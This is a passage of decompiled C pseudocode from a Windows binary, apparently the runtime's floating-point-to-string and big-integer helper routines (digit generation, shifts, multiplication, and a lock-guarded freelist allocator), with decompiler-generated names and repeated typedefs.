                                    if ((int)v23 > 1 || (unsigned int)v42 != 1 || a0->field_4 + 1 >= (int)v22)
                                    {
                                        v124 = 0;
                                    }
                                    else
                                    {
                                        v12 += 1;
                                        v124 = 1;
                                        node += 1;
                                    }
                                    v126 = v123->field_14 - 1;
                                    v125 = (unsigned int)(ExpCmpNE(*(int *)&v123[1].padding_0[4 * v126], 0) ? 63 - Clz(*(int *)&v123[1].padding_0[4 * v126]) : a0 & 0xffffffff) ^ 31;
                                }
                                v127 = v125 - node - 4 & 31;
                                v128 = v12 + (unsigned int)v127;
                                k = v127;
                                v129 = v127;
                                if (v128 > 0)
                                {
                                    v14 = v123;
                                    *(unsigned int *)&v22 = v124;
                                    v129 = k;
                                    v123 = v14;
                                    v124 = v22;
                                    v34 = sub_140006e00(v34, v128);
                                }
                                v130 = node + v129;
                                if (v130 > 0)
                                {
                                    *(unsigned int *)&v22 = v124;
                                    v124 = v22;
                                    v123 = sub_140006e00(v123, v130);
                                }
                                v131 = 2 < (int)v23;
                                v93 = v123;
                                if (!v6 || !(node = v124, v22 = v123, v93 = v22, v124 = node, sub_140006f30(v34, v123) < 0))
                                {
                                    if (v16 <= 0 && v131)
                                        goto LABEL_140005964;
                                    v21 = v10 + 1;
                                    if (v7)
                                        goto LABEL_140005a14;
                                    goto LABEL_140005c70;
                                }
                                v16 = v93;
                                *(unsigned int *)&v22 = v124;
                                node = v10 - 1;
                                v93 = v16;
                                v34 = sub_140006980(v34, 10, 0);
                                v132 = v131 & v1 <= 0;
                                if (!v7)
                                {
                                    if (v132)
                                        goto LABEL_140006344;
                                    v21 = v10;
                                    v16 = v1;
LABEL_140005c70:
                                    iter = v13;
                                    v134 = 1;
                                    v135 = v93;
                                    while (1)
                                    {
                                        k = v134;
                                        iter += 1;
                                        v136 = sub_140004de0(v34, v135) + 48;
                                        *(iter - 1) = v136;
                                        if (k >= v16)
                                            break;
                                        v34 = sub_140006980(v34, 10, 0);
                                        v134 = k + 1;
                                    }
                                    v137 = v135;
                                    v138 = 0;
                                    v139 = v88;
                                    goto LABEL_140005cc6;
                                }
                                v93 = v16;
                                v88 = sub_140006980(v88, 10, 0);
                                if (v132)
                                {
LABEL_140006344:
                                    v10 = node;
                                    v16 = v1;
LABEL_140005964:
                                    if (v16 || (v23 = sub_140006980(v93, 5, 0), v93 = v23, sub_140006f30(v34, v23) <= 0))
                                        goto LABEL_1400059d0;
                                    v80 = v13;
                                    v21 = v10 + 2;
LABEL_140005712:
                                    v13 += 1;
                                    *v80 = 49;
                                    *(unsigned int *)&v19 = 32;
                                    goto LABEL_140005721;
                                }
                                else
                                {
                                    v124 = v22;
                                    v21 = v10;
                                    v16 = v1;
LABEL_140005a14:
                                    v140 = v127 + v89;
                                    if ((int)v140 > 0)
                                    {
                                        node = v93;
                                        v22 = v124;
                                        v93 = node;
                                        v124 = v22;
                                        v88 = sub_140006e00(v88, v140);
                                    }
                                    v139 = v88;
                                    if (v124)
                                    {
                                        v22 = v93;
                                        v141 = sub_140006810(v88->field_8);
                                        memcpy(v141 + 16, &v88->field_10, v88->field_14 * 4 + 8);
                                        v93 = v22;
                                        v139 = sub_140006e00(v141, 1);
                                    }
                                    v10 = v28;
                                    v142 = 1;
                                    v22 = v93;
                                    node = v27;
                                    v143 = v13;
                                }
                                while (1)
                                {
                                    k = v142;
                                    v144 = sub_140004de0(v34, v22);
                                    v145 = v144 + 48;
                                    v146 = sub_140006f30(v34, v88);
                                    v147 = sub_140006f80(v22, v139);
                                    if (v147->field_10)
                                    {
                                        sub_140006910(v147);
                                        v148 = 1;
                                        goto LABEL_140005a6d;
                                    }
                                    v11 = v147;
                                    v14 = sub_140006f30(v34, v11);
                                    sub_140006910(v11);
                                    v149 = v14;
                                    v150 = v23;
                                    v148 = v149 | v150;
                                    if (!v149 && !v150)
                                    {
                                        v14 = *(int *)node;
                                        if (*(int *)node & 1 || v20)
                                            goto LABEL_140005a6d;
                                        v153 = v143;
                                        v137 = v22;
                                        v28 = v10;
                                        v154 = v145;
                                        if (v145 != 57)
                                        {
                                            if ((int)v146 > 0)
                                            {
                                                *(unsigned int *)&v19 = 32;
                                                v154 = (char)v144 + 49;
                                            }
                                            else
                                            {
                                                *(unsigned int *)&v19 = 16;
                                                if (v34->field_14 <= 1)
                                                    *(unsigned int *)&v19 = (v34->field_18 != 0) * 16;
                                            }
                                            *v153 = v154;
                                            v138 = v88;
                                            v151 = v153 + 1;
                                            goto LABEL_140005bb0;
                                        }
                                        else
                                        {
                                            v151 = v153 + 1;
LABEL_140006505:
                                            v138 = v88;
                                            goto LABEL_14000650b;
                                        }
                                    }
                                    v148 = v14;
LABEL_140005a6d:
                                    if ((int)v146 < 0 || !v146 && !(unsigned int)v23 && !(*(char *)node & 1))
                                    {
                                        v153 = v143;
                                        v137 = v22;
                                        v155 = v145;
                                        v28 = v10;
                                        if (!v20)
                                        {
                                            if ((int)v148 > 0)
                                                goto LABEL_1400062bd;
                                            goto LABEL_14000630e;
                                        }
                                        if (v34->field_14 > 1 || v34->field_18)
                                        {
                                            if (v20 == 2)
                                                goto LABEL_140006318;
                                            v22 = v28;
                                            v156 = v155;
                                            v157 = v153;
                                            v23 = v137;
                                            while (1)
                                            {
                                                v151 = v157 + 1;
                                                if (sub_140006f30(v23, v139) <= 0)
                                                    break;
                                                *(v151 - 1) = v156;
                                                v157 = v151;
                                                v158 = sub_140006980(v139, 10, 0);
                                                if (v88 == v139)
                                                    v88 = v158;
                                                v139 = v158;
                                                v34 = sub_140006980(v34, 10, 0);
                                                v156 = sub_140004de0(v34, v23) + 48;
                                            }
                                            v153 = v157;
                                            v137 = v23;
                                            v28 = v22;
                                            if (v156 != 57)
                                            {
                                                v19 = 0x20;
                                                v138 = v88;
                                                v155 = v156 + 1;
                                                goto LABEL_1400061a5;
                                            }
                                            goto LABEL_140006505;
                                        }
                                        else if ((int)v148 > 0)
                                        {
LABEL_1400062bd:
                                            v23 = v137;
                                            v19 = v153;
                                            v22 = v155;
                                            v34 = sub_140006e00(v34, 1);
                                            v137 = v23;
                                            v155 = v22;
                                            v153 = v19;
                                            if (sub_140006f30(v34, v23) <= 0 && (sub_140006f30(v34, v23) || !((char)v155 & 1)))
                                            {
                                                v20 = 32;
LABEL_14000630e:
                                                if (v34->field_14 > 1)
                                                {
LABEL_140006318:
                                                    v138 = v88;
                                                    *(unsigned int *)&v19 = 16;
                                                    v151 = v153 + 1;
                                                    goto LABEL_1400061a5;
                                                }
                                                else
                                                {
                                                    if (v34->field_18)
                                                    {
                                                        *(unsigned int *)&v19 = 16;
                                                        v151 = v153 + 1;
                                                        v138 = v88;
                                                        goto LABEL_1400061a5;
                                                    }
                                                    else
                                                    {
                                                        v151 = v153 + 1;
                                                        *(int *)&v19 = v20;
                                                        v138 = v88;
                                                        goto LABEL_1400061a5;
                                                    }
                                                }
                                            }
                                            else if (v155 != 57)
                                            {
                                                v20 = 32;
                                                v155 = v144 + 49;
                                                goto LABEL_14000630e;
                                            }
                                            else
                                            {
                                                v138 = v88;
                                                v151 = v153 + 1;
LABEL_14000650b:
                                                *v153 = 57;
                                                v160 = v13;
                                                iter = v151;
                                                do
                                                {
LABEL_140005f79:
                                                    v151 = iter;
                                                    iter -= 1;
                                                    if (*(v151 - 1) != 57)
                                                    {
                                                        *(unsigned int *)&v19 = 32;
                                                        *iter = *(v151 - 1) + 1;
                                                        goto LABEL_140005bb0;
                                                    }
                                                } while (iter != v160);
                                                v21 += 1;
                                                v19 = 0x20;
                                                *v13 = 49;
                                                goto LABEL_140005bb0;
                                            }
                                        }
                                        else
                                        {
                                            v138 = v88;
                                            v151 = v153 + 1;
LABEL_1400061a5:
                                            *v153 = v155;
                                            goto LABEL_140005bb0;
                                        }
                                    }
                                    v151 = v143 + 1;
                                    iter = v151;
                                    if ((int)v148 <= 0 || v20 == 2)
                                    {
                                        *(v151 - 1) = v145;
                                        if (k != v16)
                                        {
                                            v152 = v88;
                                            v34 = sub_140006980(v34, 10, 0);
                                            if (v88 != v139)
                                            {
                                                v88 = sub_140006980(v152, 10, 0);
                                                v139 = sub_140006980(v139, 10, 0);
                                            }
                                            else
                                            {
                                                v88 = sub_140006980(v152, 10, 0);
                                                v139 = v88;
                                            }
                                            v143 = v151;
                                            v142 = k + 1;
                                        }
                                        else
                                        {
                                            v136 = v145;
                                            v137 = v22;
                                            v138 = v88;
                                            v28 = v10;
LABEL_140005cc6:
                                            if (!v20)
                                            {
                                                v23 = v137;
                                                v22 = v136;
                                                v34 = sub_140006e00(v34, 1);
                                                v137 = v23;
                                                if (sub_140006f30(v34, v23) <= 0 && (sub_140006f30(v34, v23) || !(v22 & 1)))
                                                    goto LABEL_1400060ba;
LABEL_140005f66:
                                                v160 = v13;
                                                goto LABEL_140005f79;
                                            }
                                            else if (v20 != 2)
                                            {
                                                if (v34->field_14 <= 1 && !(v161 = v34->field_18, v161))
                                                    goto LABEL_140005cf1;
                                                goto LABEL_140005f66;
                                            }
                                            else
                                            {
LABEL_1400060ba:
                                                v18 = 16;
                                                if (v34->field_14 > 1)
                                                {
                                                    do
                                                    {
LABEL_140005d00:
                                                        v151 = iter;
                                                        iter -= 1;
                                                        v19 = (char *)v18;
                                                    } while (*iter == 48);
                                                }
                                                else
                                                {
                                                    v161 = v34->field_18;
LABEL_140005cf1:
                                                    v18 = (v161 != 0) * 16;
                                                    goto LABEL_140005d00;
                                                }
                                            }
LABEL_140005bb0:
                                            v88 = v139;
                                            sub_140006910(v137);
                                            if (v88)
                                            {
                                                if (v138 && v138 != v88)
                                                    sub_140006910(v138);
                                                v80 = v13;
                                                v13 = v151;
LABEL_14000572e:
                                                sub_140006910(v88);
                                            }
                                            else
                                            {
                                                v80 = v13;
                                                v13 = v151;
                                                break;
                                            }
                                        }
                                    }
                                    else
                                    {
                                        v153 = v143;
                                        v137 = v22;
                                        v28 = v10;
                                        if (v145 == 57)
                                            goto LABEL_140006505;
                                        v138 = v88;
                                        *(unsigned int *)&v19 = 32;
                                        *v153 = (char)v145 + 1;
                                        goto LABEL_140005bb0;
                                    }
                                }
                            }
                        }
                    }
LABEL_140005736:
                    sub_140006910(v34);
                    *v13 = 0;
                    *a6 = v21;
                    v163 = a7;
                    if (v163)
                        *v163 = v13;
                    *v28 = *v28 | (unsigned int)v19;
                    return v80;
                }
                sub_140006910(v34);
            }
            *a6 = 1;
            return sub_140004d30("0", a7, 1);
        }
        if (v29 != 4)
            return 0;
        v164 = a7;
        v165 = 3;
        v166 = "NaN";
        *a6 = -0x8000;
    }
    else
    {
        v164 = a7;
        v165 = 8;
        v166 = "Infinity";
        *a6 = -0x8000;
    }
    return sub_140004d30(v166, v164, v165);
}



void sub_140006580(unsigned int *a0, unsigned int a1)
{
    unsigned long v1;  // rbx
    int v2;  // r12d
    unsigned int *v11;  // r8
    unsigned int *iter;  // rax
    unsigned int *node;  // rdi
    unsigned int v14;  // eax
    unsigned int *v3;  // r13
    unsigned long v4;  // r12
    unsigned int *v5;  // r11
    unsigned int *iter1;  // rsi
    char v7;  // dl
    unsigned int *i;  // r8
    unsigned int v9;  // r9d
    unsigned int *iter2;  // rsi

    v1 = a0[5];
    v2 = (int)(a1) >> 5;
    if ((int)v1 <= v2)
    {
        a0[5] = 0;
        a0[6] = 0;
        return;
    }
    v3 = a0 + 6;
    v4 = v2;
    v5 = &v3[v1];
    iter1 = &v3[v4];
    v7 = (char)a1 & 31;
    if (a1 & 31)
    {
        i = iter1 + 1;
        v9 = *iter1 >> (v7 & 31);
        if (i < v5)
        {
            iter2 = v3;
            do
            {
                iter2 += 1;
                v11 = i + 1;
                *(unsigned int *)((char *)iter2 - 4) = *i << ((char)(32 - v7) & 31) | v9;
                v9 = (unsigned int)(*(int *)((char *)v11 - 4)) >> (v7 & 31);
                i = v11;
            } while (i < v5);
            iter = (char *)&v3[v1 + -1 * v4] - 4;
            *iter = v9;
            if (v9)
                goto LABEL_14000662b;
        }
        else
        {
            a0[6] = v9;
            if (!v9)
            {
                a0[5] = 0;
                a0[6] = 0;
                return;
            }
            iter = v3;
LABEL_14000662b:
            iter += 1;
        }
    }
    else
    {
        node = v3;
        if (iter1 >= v5)
        {
            a0[5] = 0;
            a0[6] = 0;
            return;
        }
        do
        {
            *node = *iter1;
            node += 1;
            iter1 += 1;
        } while (iter1 < v5);
        iter = &v3[v1 + -1 * v4];
    }
    v14 = (long long)(iter - v3) >> 2;
    a0[5] = v14;
    if (v14)
        return;
    a0[6] = 0;
    return;
}


typedef struct st_140006690_0 {
    char padding_0[20];
    int field_14;
    unsigned int field_18;
} st_140006690_0;


unsigned int sub_140006690(st_140006690_0 *a0)
{
    unsigned int *v1;  // rax
    unsigned int *v2;  // rcx
    unsigned int v3;  // edx
    unsigned int v4;  // edx

    v1 = &a0->field_18;
    v2 = &v1[a0->field_14];
    v3 = 0;
    if (v1 >= v2)
        return 0;
    while (1)
    {
        v4 = v3;
        if (*v1)
            break;
        v1 += 1;
        v3 = v4 + 32;
        if (v1 >= v2)
            return v4 + 32;
    }
    if (v1 >= v2)
        return v4;
    return v4 + (unsigned int)(!*v1 ? 32 : CtzNat(*v1) & 0xffffffff);
}


typedef struct LIST_ENTRY {
    struct LIST_ENTRY *Flink;
    struct LIST_ENTRY *Blink;
} LIST_ENTRY;

typedef struct CRITICAL_SECTION_DEBUG {
    unsigned short Type;
    unsigned short CreatorBackTraceIndex;
    struct CRITICAL_SECTION *CriticalSection;
    LIST_ENTRY ProcessLocksList;
    unsigned int EntryCount;
    unsigned int ContentionCount;
    unsigned int Flags;
    unsigned short CreatorBackTraceIndexHigh;
    unsigned short Identifier;
} CRITICAL_SECTION_DEBUG;

typedef struct CRITICAL_SECTION {
    struct CRITICAL_SECTION_DEBUG *DebugInfo;
    int LockCount;
    int RecursionCount;
    HANDLE OwningThread;
    HANDLE LockSemaphore;
    UIntPtr SpinCount;
} CRITICAL_SECTION;

extern unsigned int g_14000caf0;
extern struct_g_14000cb00 g_14000cb00;
extern struct_g_14000cb28 g_14000cb28;

void sub_1400066d0(unsigned int a0)
{
    unsigned int v1;  // eax
    unsigned int v2;  // eax

    v1 = g_14000caf0;
    if (v1 != 2)
    {
        if (v1)
        {
            if (v1 != 1)
                return;
            goto LABEL_1400066f7;
        }
        InterlockedExchange(&g_14000caf0, 1);
        if (!g_14000caf0)
        {
            InitializeCriticalSection(&g_14000cb00.DebugInfo);
            InitializeCriticalSection(&g_14000cb28.DebugInfo);
            sub_140001440(sub_1400067c0);
LABEL_14000675c:
            g_14000caf0 = 2;
        }
        else
        {
            if (g_14000caf0 == 2)
                goto LABEL_14000675c;
            v2 = g_14000caf0;
            if (g_14000caf0 != 1)
                goto LABEL_140006712;
LABEL_1400066f7:
            do
            {
                Sleep(1);
                v2 = g_14000caf0;
            } while (g_14000caf0 == 1);
LABEL_140006712:
            if (v2 != 2)
                return;
        }
    }
    EnterCriticalSection((-a0 & 40) + (char *)&g_14000cb00.DebugInfo);
    return;
}


typedef struct LIST_ENTRY {
    struct LIST_ENTRY *Flink;
    struct LIST_ENTRY *Blink;
} LIST_ENTRY;

typedef struct CRITICAL_SECTION_DEBUG {
    unsigned short Type;
    unsigned short CreatorBackTraceIndex;
    struct CRITICAL_SECTION *CriticalSection;
    LIST_ENTRY ProcessLocksList;
    unsigned int EntryCount;
    unsigned int ContentionCount;
    unsigned int Flags;
    unsigned short CreatorBackTraceIndexHigh;
    unsigned short Identifier;
} CRITICAL_SECTION_DEBUG;

typedef struct CRITICAL_SECTION {
    struct CRITICAL_SECTION_DEBUG *DebugInfo;
    int LockCount;
    int RecursionCount;
    HANDLE OwningThread;
    HANDLE LockSemaphore;
    UIntPtr SpinCount;
} CRITICAL_SECTION;

extern unsigned int g_14000caf0;
extern struct_g_14000cb00 g_14000cb00;
extern struct_g_14000cb28 g_14000cb28;

unsigned int sub_1400067c0(void)
{
    InterlockedExchange(&g_14000caf0, 3);
    if (g_14000caf0 == 2)
    {
        DeleteCriticalSection(&g_14000cb00.DebugInfo);
        return (unsigned long long)DeleteCriticalSection(&g_14000cb28.DebugInfo);
    }
    return g_14000caf0;
}


typedef struct LIST_ENTRY {
    struct LIST_ENTRY *Flink;
    struct LIST_ENTRY *Blink;
} LIST_ENTRY;

typedef struct CRITICAL_SECTION_DEBUG {
    unsigned short Type;
    unsigned short CreatorBackTraceIndex;
    struct CRITICAL_SECTION *CriticalSection;
    LIST_ENTRY ProcessLocksList;
    unsigned int EntryCount;
    unsigned int ContentionCount;
    unsigned int Flags;
    unsigned short CreatorBackTraceIndexHigh;
    unsigned short Identifier;
} CRITICAL_SECTION_DEBUG;

typedef struct CRITICAL_SECTION {
    struct CRITICAL_SECTION_DEBUG *DebugInfo;
    int LockCount;
    int RecursionCount;
    HANDLE OwningThread;
    HANDLE LockSemaphore;
    UIntPtr SpinCount;
} CRITICAL_SECTION;

extern char *g_140008080;
extern char *g_14000caa0[];
extern unsigned int g_14000caf0;
extern struct_g_14000cb00 g_14000cb00;

char * sub_140006810(unsigned int a0)
{
    unsigned long idx;  // rcx
    char *ptr;  // rax
    unsigned long v4;  // 4116
    int v5;  // esi
    unsigned long long v6;  // rcx
    unsigned long v7;  // 4118
    char *v0;  // [bp-0x20]

    sub_1400066d0(0);
    if ((int)a0 <= 9)
    {
        idx = a0;
        ptr = g_14000caa0[idx];
        if (ptr)
        {
            v4 = g_14000caf0;
            g_14000caa0[idx] = *(long long *)ptr;
            if ((unsigned int)v4 == 2)
                goto LABEL_14000684d;
        }
        else
        {
            v5 = 1 << ((char)a0 & 31);
            ptr = g_140008080;
            v6 = (v5 - 1) * 4 + 39 >> 3;
            if ((ptr - 5368758688 >> 3) + v6 > 288)
                goto LABEL_140006884;
            g_140008080 = &ptr[8 * v6];
LABEL_140006892:
            v7 = g_14000caf0;
            *(unsigned int *)&ptr[8] = a0;
            *(int *)&ptr[12] = v5;
            if ((unsigned int)v7 == 2)
            {
LABEL_14000684d:
                v0 = ptr;
                LeaveCriticalSection(&g_14000cb00.DebugInfo);
                ptr = v0;
            }
        }
        *(unsigned long long *)&ptr[16] = 0;
        return ptr;
    }
    v5 = 1 << ((char)a0 & 31);
    v6 = (v5 - 1) * 4 + 39 >> 3 & 0xffffffff;
LABEL_140006884:
    ptr = malloc(v6 * 8);
    if (!ptr)
        return ptr;
    goto LABEL_140006892;
}


typedef struct st_140006910_0 {
    unsigned long long field_0;
    int field_8;
} st_140006910_0;

typedef struct LIST_ENTRY {
    struct LIST_ENTRY *Flink;
    struct LIST_ENTRY *Blink;
} LIST_ENTRY;

typedef struct CRITICAL_SECTION_DEBUG {
    unsigned short Type;
    unsigned short CreatorBackTraceIndex;
    struct CRITICAL_SECTION *CriticalSection;
    LIST_ENTRY ProcessLocksList;
    unsigned int EntryCount;
    unsigned int ContentionCount;
    unsigned int Flags;
    unsigned short CreatorBackTraceIndexHigh;
    unsigned short Identifier;
} CRITICAL_SECTION_DEBUG;

typedef struct CRITICAL_SECTION {
    struct CRITICAL_SECTION_DEBUG *DebugInfo;
    int LockCount;
    int RecursionCount;
    HANDLE OwningThread;
    HANDLE LockSemaphore;
    UIntPtr SpinCount;
} CRITICAL_SECTION;

extern unsigned long long g_14000caa0[];
extern unsigned int g_14000caf0;
extern struct_g_14000cb00 g_14000cb00;

void sub_140006910(st_140006910_0 *ptr)
{
    unsigned long idx;  // rdx
    unsigned long v2;  // 4129
    unsigned long long v3;  // rcx

    if (!ptr)
    {
        return;
    }
    else if (ptr->field_8 > 9)
    {
        free(ptr);
        return;
    }
    else
    {
        sub_1400066d0(0);
        idx = ptr->field_8;
        v2 = g_14000caf0;
        v3 = g_14000caa0[idx];
        g_14000caa0[idx] = ptr;
        ptr->field_0 = v3;
        if ((unsigned int)v2 != 2)
            return;
        LeaveCriticalSection(&g_14000cb00.DebugInfo);
        return;
    }
}


typedef struct st_140006980_0 {
    char padding_0[8];
    unsigned int field_8;
    int field_c;
    char field_10;
    char padding_11[3];
    int field_14;
} st_140006980_0;

typedef struct ustruct_13 {
    unsigned long long field_0;
    int field_8;
    int field_c;
    char field_10;
    char padding_11[3];
    int field_14;
} ustruct_13;


st_140006980_0 * sub_140006980(ustruct_13 *a0, int a1, int a2)
{
    int i;  // edi
    unsigned long long v2;  // rsi
    unsigned long long v3;  // rcx
    unsigned long long v4;  // rax
    st_140006980_0 *v5;  // r12
    st_140006980_0 *v6;  // r12

    i = a0->field_14;
    v2 = a2;
    v3 = 0;
    do
    {
        v4 = a1 * *(int *)((char *)a0 + 4 * v3 + 24) + v2;
        *(unsigned int *)((char *)a0 + 4 * v3 + 24) = v4;
        v3 += 1;
        v2 = v4 >> 32;
    } while (i > (int)v3);
    if (!v2)
    {
        return a0;
    }
    else if (a0->field_c > i)
    {
        *(unsigned int *)((char *)a0 + 4 * i + 24) = v2;
        a0->field_14 = i + 1;
        return a0;
    }
    else
    {
        v5 = sub_140006810(a0->field_8 + 1);
        if (v5)
        {
            memcpy(&v5->field_10, &a0->field_10, a0->field_14 * 4 + 8);
            sub_140006910(a0);
            v6 = v5;
            *(unsigned int *)&v6[1].padding_0[4 * i] = v2;
            v6->field_14 = i + 1;
            return v6;
        }
        return v5;
    }
}


typedef struct LIST_ENTRY {
    struct LIST_ENTRY *Flink;
    struct LIST_ENTRY *Blink;
} LIST_ENTRY;

typedef struct CRITICAL_SECTION_DEBUG {
    unsigned short Type;
    unsigned short CreatorBackTraceIndex;
    struct CRITICAL_SECTION *CriticalSection;
    LIST_ENTRY ProcessLocksList;
    unsigned int EntryCount;
    unsigned int ContentionCount;
    unsigned int Flags;
    unsigned short CreatorBackTraceIndexHigh;
    unsigned short Identifier;
} CRITICAL_SECTION_DEBUG;

typedef struct CRITICAL_SECTION {
    struct CRITICAL_SECTION_DEBUG *DebugInfo;
    int LockCount;
    int RecursionCount;
    HANDLE OwningThread;
    HANDLE LockSemaphore;
    UIntPtr SpinCount;
} CRITICAL_SECTION;

extern char *g_140008080;
extern char *g_14000caa8;
extern unsigned int g_14000caf0;
extern struct_g_14000cb00 g_14000cb00;

char * sub_140006a40(unsigned int a0)
{
    char *ptr;  // rax
    unsigned long v3;  // 4112
    unsigned long v4;  // 4114
    char *v0;  // [bp-0x20]

    sub_1400066d0(0);
    ptr = g_14000caa8;
    if (ptr)
    {
        v3 = g_14000caf0;
        g_14000caa8 = *(long long *)ptr;
        if ((unsigned int)v3 == 2)
            goto LABEL_140006ad8;
    }
    else
    {
        ptr = g_140008080;
        if ((ptr - 5368758688 >> 3) + 5 > 288)
        {
            ptr = malloc(40);
            if (!ptr)
                return ptr;
        }
        else
        {
            g_140008080 = ptr + 40;
        }
        v4 = g_14000caf0;
        *(unsigned long long *)&ptr[8] = 8589934593;
        if ((unsigned int)v4 == 2)
        {
LABEL_140006ad8:
            v0 = ptr;
            LeaveCriticalSection(&g_14000cb00.DebugInfo);
            ptr = v0;
        }
    }
    *(unsigned int *)&ptr[24] = a0;
    *(unsigned long long *)&ptr[16] = 0x100000000;
    return ptr;
}


typedef struct st_140006b00_0 {
    char padding_0[8];
    unsigned int field_8;
    int field_c;
    char padding_10[4];
    int field_14;
    unsigned int field_18;
    char field_19;
} st_140006b00_0;


int * sub_140006b00(st_140006b00_0 *a0, st_140006b00_0 *a1)
{
    unsigned long v1;  // r14
    unsigned long v2;  // r13
    st_140006b00_0 *v11;  // r9
    unsigned int *v12;  // rsi
    unsigned int *v13;  // r9
    unsigned int *v14;  // r11
    unsigned int *v15;  // r14
    unsigned int *v16;  // r13
    unsigned long long v17;  // rax
    unsigned long v18;  // r10
    unsigned long long v19;  // r8
    st_140006b00_0 *v3;  // r15
    unsigned int *v20;  // rcx
    unsigned int *i;  // rdx
    unsigned int *v22;  // rdx
    unsigned int *v23;  // rcx
    unsigned long long v24;  // rax
    int v25;  // ebx
    unsigned long v26;  // rsi
    st_140006b00_0 *v4;  // r9
    st_140006b00_0 *v6;  // r15
    unsigned int v7;  // ecx
    int v8;  // ebx
    int *v9;  // rdi
    unsigned int *iter;  // r12
    unsigned long long v0;  // [bp-0x50]

    v1 = a0->field_14;
    v2 = a1->field_14;
    v3 = a1;
    v4 = a0;
    if ((int)v1 >= (int)v2)
    {
        v1 = (int)v2;
        v3 = a0;
        v2 = (int)v1;
        v4 = a1;
    }
    v6 = v3;
    v7 = v6->field_8;
    v8 = (unsigned int)v2 + (unsigned int)v1;
    if (v6->field_c < v8)
        v7 = v6->field_8 + 1;
    v11 = v4;
    v9 = sub_140006810(v7);
    if (!v9)
        return v9;
    iter = v9 + 6;
    v12 = &iter[v8];
    if (iter < v12)
        memset(iter, 0, (v12 - v9 - 25 >> 2) * 4 + 4);
    v13 = &v11->field_18;
    v14 = &v6->field_18;
    v15 = &v13[v1];
    v16 = &v14[v2];
    if (v13 < v15)
    {
        v17 = 4;
        if ((char *)&v6->field_18 + 1 <= v16)
            v17 = (v16 - v6 - 25 >> 2) * 4 + 4;
        v0 = v17;
        while (1)
        {
            v18 = *v13;
            v13 += 1;
            if (!(unsigned int)v18)
            {
                iter += 1;
                if (v13 >= v15)
                    break;
            }
            else
            {
                v19 = 0;
                v20 = iter;
                i = v14;
                do
                {
                    v22 = i + 1;
                    v23 = v20 + 1;
                    v24 = v18 * *i + *v20 + v19;
                    *(unsigned int *)((char *)v23 - 4) = v24;
                    v19 = v24 >> 32;
                    v20 = v23;
                    i = v22;
                } while (i < v16);
                iter += 1;
                *(unsigned int *)((char *)iter + v0 - 4) = v19;
                if (v13 >= v15)
                    break;
            }
        }
    }
    v8 = v8;
    if (v8 > 0)
    {
        do
        {
            v25 = v8;
            v26 = (char *)v12 - 4;
            if (*(int *)((char *)v12 - 4))
                break;
            v8 = v25 - 1;
            v12 = v26;
        } while (v25 != 1);
    }
    v9[5] = v8;
    return v9;
}


typedef struct ustruct_15 {
    unsigned long long field_0;
    unsigned int field_8;
    int field_c;
    char padding_10[4];
    int field_14;
    unsigned int field_18;
    char field_1c;
} ustruct_15;

typedef struct ustruct_16 {
    unsigned long long field_0;
    unsigned int field_8;
    int field_c;
    char field_10;
    char padding_11[3];
    int field_14;
    unsigned int field_18;
    char field_1c;
} ustruct_16;

typedef struct st_140006c70_0 {
    struct st_140006c70_0 *field_0;
    char padding_8[12];
    unsigned long long field_14;
} st_140006c70_0;

typedef struct ustruct_17 {
    void* field_0;
    unsigned int field_8;
    int field_c;
    char padding_10[4];
    int field_14;
    unsigned long long field_18;
} ustruct_17;

typedef struct LIST_ENTRY {
    struct LIST_ENTRY *Flink;
    struct LIST_ENTRY *Blink;
} LIST_ENTRY;

typedef struct CRITICAL_SECTION_DEBUG {
    unsigned short Type;
    unsigned short CreatorBackTraceIndex;
    struct CRITICAL_SECTION *CriticalSection;
    LIST_ENTRY ProcessLocksList;
    unsigned int EntryCount;
    unsigned int ContentionCount;
    unsigned int Flags;
    unsigned short CreatorBackTraceIndexHigh;
    unsigned short Identifier;
} CRITICAL_SECTION_DEBUG;

typedef struct CRITICAL_SECTION {
    struct CRITICAL_SECTION_DEBUG *DebugInfo;
    int LockCount;
    int RecursionCount;
    HANDLE OwningThread;
    HANDLE LockSemaphore;
    UIntPtr SpinCount;
} CRITICAL_SECTION;

extern int g_140009640[];
extern ustruct_17 *g_14000c180;
extern unsigned int g_14000caf0;
extern struct_g_14000cb28 g_14000cb28;

void* sub_140006c70(ustruct_16 *a0, int a1)
{
    int v1;  // ebx
    ustruct_17 *v2;  // rdi
    ustruct_15 *v3;  // r12
    int v4;  // ebx
    void* v5;  // rax
    st_140006c70_0 *v6;  // rsi
    st_140006c70_0 *v7;  // rax

    if (!(a1 & 3) || (a0 = sub_140006980(a0, *(int *)((char *)&g_140009640[a1 & 3] - 4), 0), a0))
    {
        v1 = a1 >> 2;
        if (!(a1 >> 2))
            return a0;
        v2 = g_14000c180;
        if (v2)
        {
LABEL_140006ca7:
            v3 = a0;
            while (1)
            {
                if (!(v1 & 1))
                {
                    v4 = v1 >> 1;
                    if (!(v1 >> 1))
                        return v3;
                }
                else
                {
                    v5 = sub_140006b00(v3, v2);
                    if (!v5)
                        break;
                    sub_140006910(v3);
                    v4 = v1 >> 1;
                    v3 = v5;
                    if (!(v1 >> 1))
                        return v5;
                }
                v6 = v2->field_0;
                if (!v6)
                {
                    sub_1400066d0(1);
                    v6 = v2->field_0;
                    if (!v6)
                    {
                        v7 = sub_140006b00(v2, v2);
                        v2->field_0 = v7;
                        v6 = v7;
                        if (!v6)
                            break;
                        v6->field_0 = 0;
                    }
                    if (g_14000caf0 == 2)
                        LeaveCriticalSection(&g_14000cb28.DebugInfo);
                }
                v2 = v6;
                v1 = v4;
            }
            goto LABEL_140006d78;
        }
        sub_1400066d0(1);
        v2 = g_14000c180;
        if (v2)
        {
LABEL_140006d96:
            if (g_14000caf0 == 2)
            {
                LeaveCriticalSection(&g_14000cb28.DebugInfo);
                goto LABEL_140006ca7;
            }
        }
        else
        {
            v2 = sub_140006810(1);
            if (v2)
            {
                g_14000c180 = v2;
                *(unsigned long long *)&v2->field_14 = 2684354560001;
                v2->field_0 = 0;
                goto LABEL_140006d96;
            }
            else
            {
                g_14000c180 = 0;
            }
        }
    }
LABEL_140006d78:
    return 0;
}


typedef struct ustruct_15 {
    unsigned long long field_0;
    unsigned int field_8;
    int field_c;
    char padding_10[4];
    int field_14;
    unsigned int field_18;
    char field_1c;
} ustruct_15;

typedef struct st_140006e00_0 {
    char padding_0[20];
    int field_14;
    unsigned int field_18;
    unsigned int field_1c;
    unsigned int field_20;
} st_140006e00_0;


st_140006e00_0 * sub_140006e00(ustruct_15 *a0, unsigned int a1)
{
    unsigned int v1;  // ecx
    unsigned long long v2;  // rsi
    unsigned int *v11;  // r8
    char v12;  // r14b
    unsigned int v13;  // edx
